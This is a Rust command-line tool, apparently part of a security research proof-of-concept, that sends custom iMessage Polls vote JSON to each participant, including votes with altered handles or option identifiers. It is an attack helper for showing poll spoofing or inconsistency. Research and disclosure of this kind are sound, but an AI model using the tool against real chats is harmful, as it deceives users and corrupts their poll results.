//! Sender for custom iMessage Polls vote-reaction JSON.
//!
//! This binary is used by the PoCs that send different vote bodies to different
//! participants, including votes with altered handles or option identifiers.

#[path = "common.rs"]
mod common;

use common::{
    login, parse_participants, send_ipc_request, send_poll_vote_custom_message, IpcRequest,
    DEFAULT_IPC_SOCKET,
};
use log::error;
use rustpush::util::decode_hex;
use std::env;
use std::fs::OpenOptions;
use std::io::{self, Write};
use std::path::Path;

fn log_error(msg: &str) {
    error!("{msg}");
    if let Err(err) = OpenOptions::new()
        .create(true)
        .append(true)
        .open("measurement.log")
        .and_then(|mut file| writeln!(file, "{msg}"))
    {
        error!("Failed to write to measurement.log: {err}");
    }
}

fn prompt(prompt_text: &str) -> io::Result<String> {
    print!("{prompt_text}");
    io::stdout().flush()?;
    let mut input = String::new();
    io::stdin().read_line(&mut input)?;
    Ok(input.trim().to_string())
}

fn print_usage(exe: &str) {
    eprintln!(
        "Usage: {exe} <bluebubbles_dir> <target_handle> <poll_message_guid> <poll_session_id> [--extra-participants <handle1,handle2>] [--poll-json <json>] [--part-index <n>] [--no-part] [--ipc-socket <path>] [--no-ipc] [--push-token <hex>]

Send a vote for a poll using a custom JSON payload per participant. poll_message_guid is the GUID of
the poll message. poll_session_id is the poll session UUID (from the poll balloon). You will be
prompted for each participant; enter \"-\" to skip. Defaults to using IPC at {DEFAULT_IPC_SOCKET};
use --ipc-socket to override or --no-ipc to send directly."
    );
}

#[tokio::main]
async fn main() {
    if std::env::var("RUST_LOG").is_err() {
        std::env::set_var("RUST_LOG", "info");
    }
    pretty_env_logger::try_init().unwrap();

    let args: Vec<String> = env::args().collect();
    if args.len() < 5 {
        print_usage(&args[0]);
        return;
    }

    let bluebubbles_dir = &args[1];
    let target_handle = &args[2];
    let poll_message_guid = &args[3];
    let poll_session_id = &args[4];

    let mut ipc_socket: Option<String> = Some(DEFAULT_IPC_SOCKET.to_string());
    let mut push_token_hex: Option<String> = None;
    let mut part_index: Option<u64> = None;
    let mut extra_participants: Option<String> = None;
    let mut default_poll_json: Option<String> = None;

    let mut idx = 5;
    while idx < args.len() {
        match args[idx].as_str() {
            "--ipc-socket" => {
                if idx + 1 >= args.len() {
                    log_error("--ipc-socket requires a path");
                    print_usage(&args[0]);
                    return;
                }
                ipc_socket = Some(args[idx + 1].clone());
                idx += 1;
            }
            "--no-ipc" => {
                ipc_socket = None;
            }
            "--push-token" => {
                if idx + 1 >= args.len() {
                    log_error("--push-token requires a hex string");
                    print_usage(&args[0]);
                    return;
                }
                push_token_hex = Some(args[idx + 1].clone());
                idx += 1;
            }
            "--extra-participants" => {
                if idx + 1 >= args.len() {
                    log_error("--extra-participants requires a handle list");
                    print_usage(&args[0]);
                    return;
                }
                extra_participants = Some(args[idx + 1].clone());
                idx += 1;
            }
            "--poll-json" => {
                if idx + 1 >= args.len() {
                    log_error("--poll-json requires a JSON string");
                    print_usage(&args[0]);
                    return;
                }
                default_poll_json = Some(args[idx + 1].clone());
                idx += 1;
            }
            "--part-index" => {
                if idx + 1 >= args.len() {
                    log_error("--part-index requires a number");
                    print_usage(&args[0]);
                    return;
                }
                part_index = match args[idx + 1].parse::<u64>() {
                    Ok(value) => Some(value),
                    Err(err) => {
                        log_error(&format!("Invalid --part-index value: {err}"));
                        return;
                    }
                };
                idx += 1;
            }
            "--no-part" => {
                part_index = None;
            }
            "--help" | "-h" => {
                print_usage(&args[0]);
                return;
            }
            flag => {
                log_error(&format!("Unknown flag: {flag}"));
                print_usage(&args[0]);
                return;
            }
        }
        idx += 1;
    }

    let participants = parse_participants(target_handle, extra_participants.as_deref());

    if let Some(socket) = ipc_socket {
        for participant in &participants {
            let prompt_text = if default_poll_json.is_some() {
                format!("Poll vote JSON for {participant} (blank for default, '-' to skip): ")
            } else {
                format!("Poll vote JSON for {participant} (blank to skip): ")
            };
            let poll_json = match prompt(&prompt_text) {
                Ok(text) => text,
                Err(err) => {
                    log_error(&format!("Failed to read JSON: {err}"));
                    continue;
                }
            };
            let poll_json = if poll_json.trim().is_empty() {
                match default_poll_json.as_deref() {
                    Some(default_json) => default_json.to_string(),
                    None => continue,
                }
            } else if poll_json.trim() == "-" {
                continue;
            } else {
                poll_json
            };

            match send_ipc_request(
                Path::new(&socket),
                &IpcRequest::SendPollVoteCustom {
                    participants: participants.clone(),
                    target: participant.clone(),
                    poll_message_guid: poll_message_guid.to_string(),
                    poll_session_id: poll_session_id.to_string(),
                    poll_json,
                    part_index,
                    push_token: push_token_hex.clone(),
                },
            )
            .await
            {
                Ok(resp) if resp.ok => {
                    println!("Poll vote sent to {participant} via IPC");
                }
                Ok(resp) => {
                    log_error(
                        &format!(
                            "IPC send failed for {participant}{}",
                            resp.error
                                .as_deref()
                                .map(|e| format!(": {e}"))
                                .unwrap_or_default()
                        ),
                    );
                }
                Err(err) => {
                    log_error(&format!("Failed to send IPC request to {socket}: {err}"));
                }
            }
        }
        return;
    }

    let push_token = match push_token_hex {
        Some(hex) => match decode_hex(&hex) {
            Ok(bytes) => Some(bytes),
            Err(err) => {
                log_error(&format!("Invalid --push-token hex: {err}"));
                return;
            }
        },
        None => None,
    };

    let client = login(bluebubbles_dir).await;

    for participant in &participants {
        let prompt_text = if default_poll_json.is_some() {
            format!("Poll vote JSON for {participant} (blank for default, '-' to skip): ")
        } else {
            format!("Poll vote JSON for {participant} (blank to skip): ")
        };
        let poll_json = match prompt(&prompt_text) {
            Ok(text) => text,
            Err(err) => {
                log_error(&format!("Failed to read JSON: {err}"));
                continue;
            }
        };
        let poll_json = if poll_json.trim().is_empty() {
            match default_poll_json.as_deref() {
                Some(default_json) => default_json.to_string(),
                None => continue,
            }
        } else if poll_json.trim() == "-" {
            continue;
        } else {
            poll_json
        };

        match send_poll_vote_custom_message(
            &client,
            participants.clone(),
            participant,
            poll_message_guid,
            poll_session_id,
            &poll_json,
            part_index,
            None,
            push_token.clone(),
        )
        .await
        {
            Ok(_) => println!("Poll vote sent to {participant} successfully!"),
            Err(err) => log_error(&format!("Failed to send poll vote to {participant}: {err}")),
        }
    }
}
